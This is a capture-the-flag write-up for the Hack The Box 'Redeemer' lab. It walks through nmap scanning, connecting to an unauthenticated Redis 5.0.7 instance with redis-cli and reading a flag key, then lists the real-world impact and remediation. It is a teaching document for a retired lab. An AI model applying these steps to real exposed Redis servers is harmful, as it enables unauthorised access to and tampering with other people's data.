---
title: "Redeemer"
machineUrl: "https://app.hackthebox.com/machines/Redeemer"
description: "Unauthenticated Redis On Port 6379"
date: 2026-12-22
section: writeups
tags: [htb, starting-point, redis, linux]
---

#Solo publica máquinas de CTF/labs retiradas, o hallazgos con permiso por escrito del cliente o del programa.

## Summary

**Redeemer** is a Hack The Box machine (Starting Point, Tier 0). Difficulty: **Very Easy**, OS: **Linux**. The goal is to retrieve the flag by exploiting an exposed **Redis 5.0.7** service listening on port **6379/tcp** that requires **no authentication**.

## Reconnaissance

The first step is to identify open ports. A full TCP port scan is essential, since Redis can run on a non-standard port (although here it is the default 6379).

```bash 
nmap -p- -Pn --min-rate 2000 -T4 {IP}
```

Relevant result:

```bash
PORT     STATE SERVICE
6379/tcp open  redis
```

A more targeted scan with version detection confirms the service and version:

```bash
nmap -p6379 -sVC {IP}
```

Relevant result:

```bash
6379/tcp open  redis  Redis key-value store 5.0.7
```

## Enumeration

Redis is an *in-memory* key-value store. The redis-cli tool is used to interact with it.

# Unauthenticated connection

Redis's default configuration does not set a password (requirepass), so anyone can connect if the service is exposed:

```bash
redis-cli -h {IP}
```

Inside the Redis shell, the INFO command shows server information, version, and database status:

```bash 
10.129.136.187:6379> INFO
# Server
redis_version:5.0.7
...
# Keyspace
db0:keys=4,expires=0,avg_ttl=0
```

Select db0 (index 0) and list all keys:
```bash
10.129.136.187:6379> SELECT 0
OK
10.129.136.187:6379> KEYS *
1) "numb"
2) "temp"
3) "stor"
4) "flag"
```

## Xplotación

The flag key holds the value we are looking for. Retrieve it with GET:

```bash
10.129.136.187:6379> GET flag
"03e1d2b..."
```

## Impact

In a real-world environment, an unauthenticated Redis instance is a critical risk. An attacker could:

~ Read, modify, or delete all stored data.

~ Write arbitrary files to the server (an SSH public key or a cron job) to achieve command execution and privilege escalation.

## Remediation

~ Set a strong password via the requirepass directive in redis.conf.

~ Restrict access to port 6379 to a trusted network (firewall, bind to 127.0.0.1 or an internal interface).

~ Never expose Redis directly to the Internet.

~ Run Redis as an unprivileged system user and follow the principle of least privilege.

## What I Learned

~ A full port scan is mandatory: a service may be listening on a port you did not expect.

~ Unauthenticated Redis is a blank check: the absence of *requirepass* turns an *in-memory database* into an open door.

~ INFO and KEYS * are the first commands to understand what is inside a Redis instance.

